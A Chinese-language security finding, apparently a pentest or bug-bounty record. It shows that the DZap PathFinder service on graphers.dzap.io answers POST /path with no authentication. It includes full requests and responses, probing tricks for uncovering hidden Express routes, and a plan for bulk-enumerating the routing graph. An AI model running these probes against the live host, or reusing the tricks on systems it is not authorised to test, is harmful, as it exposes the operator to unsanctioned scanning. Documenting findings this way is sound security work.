# DZap PathFinder `POST /path` 零鉴权图查询 / 路由枚举

## 适用面
多链 swap/bridge 聚合器（DZap 系）的内部路径寻优服务 `graphers.<主域>` 被公开解析。正常该服务只应由
App 后端（app.&lt;主域&gt;）调用，实测公网零凭据可直接调用其功能面 `/path`，取得生产路由结果。

本条目与同服务条目 `dzap-pathfinder-status-unauth-cors-wildcard-write-methods`（/status 元数据面）互补，
不重复：那条只能读到 nodes/edges 规模，这条能真正取数。

## 前置条件
- `graphers.<主域>` 公网可达（Cloudflare 前置，回源 GCP 上的 Node + Express）
- 零账号 / 零 Cookie / 零 Token / 零 API Key
- **必须** `curl --noproxy '*'` 直连：走平台或本机代理时该 host 的流量抓不到、边缘响应会被改写 → 假阴性
- 需要一对**确实在服务端图里**的 (chainId, token address)；拿不到就先试主流稳定币
  （ETH 主网 USDC `0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48`、USDT `0xdAC17F958D2ee523a2206206994597C13D831ec7`）

## 0) 服务身份自述（先做，排除通配桩/蜜罐）

```
GET / HTTP/2
Host: graphers.dzap.io
```
```
200  {"message":"DZap PathFinder is running."}
```

## 1) 主判据：同链 swap（零凭据）

```
POST /path HTTP/2
Host: graphers.dzap.io
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Content-Type: application/json

{"source":{"chain":1,"address":"0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48"},
 "target":{"chain":1,"address":"0xdAC17F958D2ee523a2206206994597C13D831ec7"}}
```
```json
HTTP/2 200
content-type: application/json; charset=utf-8
access-control-allow-origin: *
content-length: 1097

{"status":"success","data":[{
  "fromChain":1,
  "fromTokenAddress":["0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48"],
  "fromTokenDetails":[{"name":"USD Coin","symbol":"USDC","decimals":6,"floor":0,
     "address":"0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48",
     "logo":"https://raw.githubusercontent.com/trustwallet/assets/master/blockchains/ethereum/assets/0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48/logo.png"}],
  "toChain":1,
  "toTokenAddress":["0xdAC17F958D2ee523a2206206994597C13D831ec7"],
  "toTokenDetails":[{"name":"USDT","symbol":"USDT","decimals":6,"floor":0,...}],
  "action":"swap","platformId":"DZap"}]}
```
判据：200 + `status=success` + `action=swap` + 真实代币元数据（不是固定样例）。

## 2) 跨链证明（说明是真图寻径，不是单链硬编码）

```
POST /path  body: {"source":{"chain":1,"address":"0xdAC17F958D2ee523a2206206994597C13D831ec7"},
                   "target":{"chain":42161,"address":"0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9"}}
```
```
200 / ~1094B / data[0].action = "bridge" / fromChain=1 / toChain=42161 / platformId="DZap"
```
同法实测通过的链路：`1→42161`、`8453→1`、`1→137`（返回 2 条：先 bridge 1→137 再 swap 137→137）、`1→56`。
说明：换链只改 chainId 和对应链上的 token 地址即可，服务端不做调用方身份/来源校验。

## 3) 方法面陷阱（最容易得出错误阴性结论的一点）

```
GET /path  →  404  <pre>Cannot GET /path</pre>
```
Express 对「路由存在但方法不匹配」与「路由根本不存在」返回**同一种** 404 形态。本项目早期用 GET
扫了 24 条路径全 404，据此判过阴性 —— 该结论不成立，是被探测方法误导。

正确探测姿势对这类 Express 服务同样适用：
1. 每条候选路径都要试 `GET` / `POST`（带 `Content-Type: application/json` 与 `{}` 空体）两遍；
2. 空体 `{}` 的 500 报错本身就是「路由存在」的证据：
   `POST /path {}` → `500 {"status":"error","message":"Cannot read properties of undefined (reading 'chain')"}`
3. 缺 `Content-Type` 发同样 JSON → 同样 500 该 message（body-parser 未解析），说明**不是**鉴权拦截；
4. 畸形 JSON → 500 且回显 body-parser 栈：`/app/node_modules/express/node_modules/body-parser/lib/types/json.js:77:19`
   （可据此确认 Express + 容器内 /app 工作目录）。

## 4) 负控 / 行为 oracle

| 请求 | 响应 | 用途 |
|---|---|---|
| `{"source":{"chain":1,"address":"0x1111111111111111111111111111111111111111"},"target":{...}}` | `500 {"status":"error","message":"Token not found: 0x1111… on chain 1"}` | 证明后端真查图数据（差异化错误），不是回放固定响应 |
| 空体 `{}` | `500 Cannot read properties of undefined (reading 'chain')` | 证明路由已注册、未过鉴权层即进 handler |
| 带伪造 `x-api-key: <任意值>` | 与不带**逐字节一致** | 该头不参与鉴权，别被"请求里要带 key"的假象误导 |
| 同参数连测 3 次 | 200 / 1097B / 0.165s、0.192s、0.170s | 结果稳定可复现 |

## 5) 暴露空间评估

```
GET /status → 200 {"status":"success","data":{"status":"running","graph_stats":{"nodes":137596,"edges":410302}}}
```
该服务图规模 137,596 节点 / 410,302 边；`/path` 按任意 (chainId, token) 组合可逐对查询，
因此可批量枚举：代币元数据（name/symbol/decimals/logo）、跨链桥接可达性、路由/协议关系。
CORS 为 `access-control-allow-origin: *`，浏览器侧也可跨域读取。

## 6) 失败常见原因
- **只用 GET 探测** → 恒 404 假阴性（见第 3 节）。
- **走代理**（本机 mitm / 平台抓包代理）→ 响应被改写或拿不到，且抓包记录为空；必须 `--noproxy '*'`。
- **token 地址不在目标链的图里** → `500 Token not found: 0x… on chain N`，不是漏洞不存在。
  跨链时尤其注意：目标链要用该链上真实存在的地址（例：Arbitrum 的 USDT `0xFd086…` 在图里，Arbitrum 原生 USDC
  `0xaf88d0…` 在该服务图里查不到）。
- **缺 `Content-Type: application/json`** → body 不被解析，得到 undefined 类 500，容易误判为路由不存在。

## 边界
只做只读查询：未调用任何写方法、未修改图数据、未做批量 DoS；`GET /path` 的 404 与空体 500 已足以完成
「路由存在 + 无鉴权」判定，无需进一步压测。